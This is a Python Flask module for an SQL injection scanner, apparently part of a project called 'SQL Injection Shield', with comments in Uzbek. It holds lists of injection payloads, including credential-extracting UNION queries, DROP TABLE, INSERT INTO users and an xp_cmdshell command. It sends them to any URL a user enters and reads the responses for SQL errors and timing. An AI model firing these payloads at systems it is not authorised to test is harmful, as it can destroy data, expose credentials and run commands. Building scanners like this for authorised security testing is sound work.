"""
SQL INJECTION SCANNER
Real sayt va serverlarni SQL Injection zaifliklariga tekshirish.
"""

from flask import Blueprint, render_template, jsonify, request, Response
from models.database import db, AttackLog
from waf.engine import WAFEngine
from datetime import datetime
import requests as http_requests
import json
import time
import uuid
import io

scanner_bp = Blueprint('scanner', __name__)
waf = WAFEngine()

# Scan tarixi (xotirada)
scan_history = []

# ============================================================
# HUJUM PAYLOAD'LARI
# ============================================================

PAYLOADS = {
    'quick': [
        ("' OR '1'='1' --", "Classic SQL Injection", "high"),
        ("admin' --", "Authentication Bypass", "high"),
        ("' OR 1=1 #", "Classic SQL Injection", "high"),
        ("' UNION SELECT NULL,NULL,NULL --", "Union-based Injection", "critical"),
        ("' AND SLEEP(3) --", "Time-based Blind", "critical"),
        ("'; DROP TABLE test --", "Stacked Query", "critical"),
    ],
    'full': [
        # Classic
        ("' OR '1'='1' --", "Classic SQL Injection", "high"),
        ("' OR '1'='1'/*", "Classic SQL Injection", "high"),
        ("' OR 1=1 --", "Classic SQL Injection", "high"),
        ("admin' --", "Authentication Bypass", "high"),
        ("' OR 'x'='x", "Classic SQL Injection", "high"),
        ("') OR ('1'='1", "Classic SQL Injection", "high"),
        ("' OR ''='", "Classic SQL Injection", "medium"),
        # Union
        ("' UNION SELECT NULL --", "Union-based Injection", "critical"),
        ("' UNION SELECT NULL,NULL --", "Union-based Injection", "critical"),
        ("' UNION SELECT NULL,NULL,NULL --", "Union-based Injection", "critical"),
        ("' UNION SELECT username,password FROM users --", "Union-based Injection", "critical"),
        ("' UNION ALL SELECT 1,2,3,4,5 --", "Union-based Injection", "critical"),
        ("' UNION SELECT table_name FROM information_schema.tables --", "Information Gathering", "critical"),
        # Boolean Blind
        ("' AND 1=1 --", "Boolean-based Blind", "medium"),
        ("' AND 1=2 --", "Boolean-based Blind", "medium"),
        ("' AND SUBSTRING(@@version,1,1)='5' --", "Boolean-based Blind", "high"),
        ("' AND (SELECT COUNT(*) FROM users)>0 --", "Boolean-based Blind", "high"),
        # Time-based
        ("' AND SLEEP(3) --", "Time-based Blind", "critical"),
        ("'; WAITFOR DELAY '0:0:3' --", "Time-based Blind", "critical"),
        ("' AND BENCHMARK(5000000,SHA1('test')) --", "Time-based Blind", "critical"),
        # Error-based
        ("' AND EXTRACTVALUE(1,CONCAT(0x7e,version())) --", "Error-based Injection", "high"),
        ("' AND UPDATEXML(1,CONCAT(0x7e,version()),1) --", "Error-based Injection", "high"),
        # Stacked
        ("'; DROP TABLE test --", "Stacked Query", "critical"),
        ("'; INSERT INTO users VALUES('hack','hack') --", "Stacked Query", "critical"),
        # Advanced
        ("' OR EXISTS(SELECT 1 FROM users) --", "Classic SQL Injection", "high"),
        ("1; EXEC xp_cmdshell('whoami')", "OS Command Injection", "critical"),
    ],
    'auth': [
        ("' OR '1'='1' --", "Auth Bypass (OR)", "high"),
        ("admin' --", "Auth Bypass (Admin)", "high"),
        ("admin'/*", "Auth Bypass (Comment)", "high"),
        ("' OR 'a'='a", "Auth Bypass (String)", "high"),
        ("') OR ('1'='1", "Auth Bypass (Bracket)", "high"),
        ("admin' OR '1'='1' --", "Auth Bypass (Admin+OR)", "high"),
        ("' OR 1=1 #", "Auth Bypass (Hash)", "high"),
        ("'=\"or", "Auth Bypass (Equals)", "medium"),
        ("admin'--", "Auth Bypass (No Space)", "high"),
        ("' OR 1=1 LIMIT 1 --", "Auth Bypass (Limit)", "high"),
    ],
    'union': [
        ("' UNION SELECT NULL --", "Union NULL 1", "critical"),
        ("' UNION SELECT NULL,NULL --", "Union NULL 2", "critical"),
        ("' UNION SELECT NULL,NULL,NULL --", "Union NULL 3", "critical"),
        ("' UNION SELECT NULL,NULL,NULL,NULL --", "Union NULL 4", "critical"),
        ("' UNION SELECT NULL,NULL,NULL,NULL,NULL --", "Union NULL 5", "critical"),
        ("' UNION SELECT 1,2,3 --", "Union Numbers", "critical"),
        ("' UNION ALL SELECT 1,@@version,3 --", "Union Version", "critical"),
        ("' UNION SELECT username,password,3 FROM users --", "Union Users", "critical"),
        ("' UNION SELECT table_name,2,3 FROM information_schema.tables --", "Union Tables", "critical"),
        ("' UNION SELECT column_name,2,3 FROM information_schema.columns --", "Union Columns", "critical"),
    ],
    'blind': [
        ("' AND 1=1 --", "Boolean True", "medium"),
        ("' AND 1=2 --", "Boolean False", "medium"),
        ("' AND SUBSTRING(database(),1,1)='a' --", "Blind DB Name", "high"),
        ("' AND ASCII(SUBSTR(database(),1,1))>64 --", "Blind ASCII", "high"),
        ("' AND (SELECT COUNT(*) FROM information_schema.tables)>0 --", "Blind Count", "high"),
        ("' AND SLEEP(3) --", "Time Sleep", "critical"),
        ("'; WAITFOR DELAY '0:0:3' --", "Time Waitfor", "critical"),
        ("' AND IF(1=1,SLEEP(3),0) --", "Time IF", "critical"),
        ("' AND (SELECT CASE WHEN (1=1) THEN SLEEP(3) ELSE 0 END) --", "Time CASE", "critical"),
        ("' OR SLEEP(3)=0 --", "Time OR", "critical"),
    ],
}


def detect_vulnerability(response, payload, original_response=None, start_time=None):
    """
    Javobni tahlil qilib zaiflik borligini aniqlash.
    
    Usullar:
    1. Response body'da SQL xatolik xabarlari bor-yo'qligini tekshirish
    2. Response vaqtini tahlil qilish (time-based)
    3. Response farqini tahlil qilish (boolean-based)
    4. Status code farqini tekshirish
    """
    indicators = {
        'vulnerable': False,
        'details': '',
        'evidence': []
    }

    response_text = response.text.lower() if response.text else ''
    elapsed = response.elapsed.total_seconds()

    # 1. SQL Error messages
    sql_errors = [
        'sql syntax', 'mysql_fetch', 'you have an error in your sql',
        'warning: mysql', 'unclosed quotation mark', 'microsoft ole db',
        'odbc sql server driver', 'sqlstate', 'pg_query', 'pg_exec',
        'sqlite3.operationalerror', 'oracle error', 'ora-', 'db2 sql error',
        'syntax error at or near', 'unterminated string', 'sql command not properly ended',
        'invalid query', 'mysql_num_rows', 'mysql_result', 'supplied argument is not a valid mysql',
        'operationalerror', 'programmingerror', 'integrityerror',
    ]

    for error in sql_errors:
        if error in response_text:
            indicators['vulnerable'] = True
            indicators['details'] = f"SQL xatolik xabari aniqlandi: '{error}'"
            indicators['evidence'].append(f"Error pattern: {error}")
            break

    # 2. Time-based detection
    if 'sleep' in payload.lower() or 'waitfor' in payload.lower() or 'benchmark' in payload.lower():
        if elapsed >= 2.5:
            indicators['vulnerable'] = True
            indicators['details'] = f"Time-based: javob {elapsed:.1f}s (kutilgan >= 3s)"
            indicators['evidence'].append(f"Response time: {elapsed:.1f}s")

    # 3. Authentication bypass detection
    if original_response and response.status_code == 200:
        if ('success' in response_text or 'welcome' in response_text or 
            'xush kelibsiz' in response_text or 'dashboard' in response_text):
            if 'error' in original_response.text.lower() or 'noto' in original_response.text.lower():
                indicators['vulnerable'] = True
                indicators['details'] = "Authentication bypass: login muvaffaqiyatli"
                indicators['evidence'].append("Login success with injection payload")

    # 4. Content length farqi (boolean-based)
    if original_response:
        len_diff = abs(len(response.text) - len(original_response.text))
        if len_diff > 200 and "union" in payload.lower():
            indicators['vulnerable'] = True
            indicators['details'] = f"Content length farqi: {len_diff} bytes (UNION natijasi)"
            indicators['evidence'].append(f"Content diff: {len_diff} bytes")

    # 5. Status code anomaly
    if response.status_code == 500:
        indicators['vulnerable'] = True
        indicators['details'] = "Server 500 xatolik qaytardi (SQL error)"
        indicators['evidence'].append(f"HTTP {response.status_code}")

    return indicators


@scanner_bp.route('/')
def index():
    return render_template('scanner/index.html')


@scanner_bp.route('/api/scan', methods=['POST'])
def run_scan():
    """SSE (Server-Sent Events) orqali real-time scan"""
    data = request.get_json()
    target_url = data.get('url', '')
    scan_type = data.get('scan_type', 'quick')
    method = data.get('method', 'POST')
    params_text = data.get('params', '')

    # Parametrlarni parse qilish
    params = {}
    for line in params_text.strip().split('\n'):
        if '=' in line:
            key, value = line.split('=', 1)
            params[key.strip()] = value.strip()

    payloads = PAYLOADS.get(scan_type, PAYLOADS['quick'])

    def generate():
        results = []
        total = len(payloads)

        # Original response olish (taqqoslash uchun)
        original_response = None
        try:
            if method == 'POST':
                original_response = http_requests.post(target_url, data=params, timeout=10, allow_redirects=False)
            else:
                original_response = http_requests.get(target_url, params=params, timeout=10, allow_redirects=False)
        except Exception:
            pass

        yield f"data: {json.dumps({'type': 'progress', 'percent': 0, 'message': f'Target: {target_url}'})}\n\n"

        for i, (payload, attack_type, severity) in enumerate(payloads):
            if not scanRunning_check():
                break

            percent = int(((i + 1) / total) * 100)
            yield f"data: {json.dumps({'type': 'progress', 'percent': percent, 'message': f'[{i+1}/{total}] Testing: {payload[:30]}...'})}\n\n"

            # Payload ni parametrlarga qo'shish
            test_params = params.copy()
            if test_params:
                first_key = list(test_params.keys())[0]
                test_params[first_key] = payload
            else:
                test_params = {'input': payload}

            result = {
                'payload': payload,
                'attack_type': attack_type,
                'severity': severity,
                'vulnerable': False,
                'details': 'Xavfsiz - hujum o\'tmadi',
                'response_code': 0,
                'response_time': 0,
            }

            try:
                start_time = time.time()
                if method == 'POST':
                    resp = http_requests.post(target_url, data=test_params, timeout=15, allow_redirects=False)
                else:
                    resp = http_requests.get(target_url, params=test_params, timeout=15, allow_redirects=False)

                elapsed = time.time() - start_time
                result['response_code'] = resp.status_code
                result['response_time'] = round(elapsed, 2)

                # Zaiflikni aniqlash
                vuln_check = detect_vulnerability(resp, payload, original_response, start_time)
                if vuln_check['vulnerable']:
                    result['vulnerable'] = True
                    result['details'] = vuln_check['details']

            except http_requests.exceptions.Timeout:
                # Timeout - time-based injection belgisi bo'lishi mumkin
                if 'sleep' in payload.lower() or 'waitfor' in payload.lower():
                    result['vulnerable'] = True
                    result['details'] = 'Timeout - time-based injection belgisi'
                    result['response_time'] = 15
                else:
                    result['details'] = 'Request timeout'
            except http_requests.exceptions.ConnectionError:
                result['details'] = 'Connection refused - server ishlamayapti'
            except Exception as e:
                result['details'] = f'Xatolik: {str(e)[:50]}'

            results.append(result)
            yield f"data: {json.dumps({'type': 'result', **result})}\n\n"
            time.sleep(0.3)  # Rate limiting

        # Yakuniy natija
        vulns = sum(1 for r in results if r['vulnerable'])
        
        # Tarixga saqlash
        scan_record = {
            'id': str(uuid.uuid4()),
            'timestamp': datetime.utcnow().isoformat(),
            'url': target_url,
            'scan_type': scan_type,
            'method': method,
            'total_tests': len(results),
            'vulnerabilities': vulns,
            'results': results
        }
        scan_history.append(scan_record)

        # Bazaga ham saqlash
        if vulns > 0:
            for r in results:
                if r['vulnerable']:
                    log = AttackLog(
                        ip_address='scanner',
                        attack_type=r['attack_type'],
                        payload=r['payload'],
                        endpoint=target_url,
                        blocked=False,
                        severity=r['severity'],
                        user_agent='SQL Injection Scanner'
                    )
                    db.session.add(log)
            try:
                db.session.commit()
            except Exception:
                db.session.rollback()

        yield f"data: {json.dumps({'type': 'complete', 'total': len(results), 'vulnerabilities': vulns})}\n\n"

    return Response(generate(), mimetype='text/event-stream')


def scanRunning_check():
    """Scan to'xtatish tekshiruvi (kelajakda ishlatiladi)"""
    return True


@scanner_bp.route('/api/history')
def get_history():
    """Scan tarixi"""
    return jsonify({
        'history': [{
            'id': s['id'],
            'timestamp': s['timestamp'],
            'url': s['url'],
            'scan_type': s['scan_type'],
            'total_tests': s['total_tests'],
            'vulnerabilities': s['vulnerabilities']
        } for s in reversed(scan_history[-20:])]
    })


@scanner_bp.route('/api/report', methods=['POST'])
def generate_report():
    """PDF hisobot yaratish (oddiy text formatda)"""
    data = request.get_json()
    results = data.get('results', [])
    target_url = data.get('url', 'N/A')

    # PDF o'rniga HTML hisobot (PDF uchun qo'shimcha kutubxona kerak)
    report_content = f"""
==============================================================
    SQL INJECTION VULNERABILITY REPORT
    SQL Injection Zaiflik Hisoboti
==============================================================

Target URL: {target_url}
Sana: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
Scanner: SQL Injection Shield v1.0

--------------------------------------------------------------
XULOSA:
--------------------------------------------------------------
Jami testlar:        {len(results)}
Zaifliklar:          {sum(1 for r in results if r.get('vulnerable'))}
Xavfsiz:             {sum(1 for r in results if not r.get('vulnerable'))}

--------------------------------------------------------------
ANIQLANGAN ZAIFLIKLAR:
--------------------------------------------------------------
"""
    vuln_num = 0
    for r in results:
        if r.get('vulnerable'):
            vuln_num += 1
            report_content += f"""
#{vuln_num}. {r.get('attack_type', 'Unknown')}
    Daraja:   {r.get('severity', 'unknown').upper()}
    Payload:  {r.get('payload', '')}
    Tafsilot: {r.get('details', '')}
    HTTP:     {r.get('response_code', 'N/A')}
    Vaqt:     {r.get('response_time', 'N/A')}s
"""

    report_content += """
--------------------------------------------------------------
TAVSIYALAR:
--------------------------------------------------------------
1. Barcha SQL so'rovlarni parameterized queries ga o'tkazing
2. Input validation va sanitization qo'shing
3. WAF (Web Application Firewall) o'rnating
4. Xatolik xabarlarini production da yashiring
5. Minimal huquq prinsipi (least privilege) qo'llang
6. Muntazam xavfsizlik auditini o'tkazing

==============================================================
    Generated by SQL Injection Shield
    https://github.com/Ahmadkhojaev/sql-injection-shield
==============================================================
"""

    return Response(
        report_content,
        mimetype='text/plain',
        headers={'Content-Disposition': 'attachment; filename=sql_injection_report.txt'}
    )
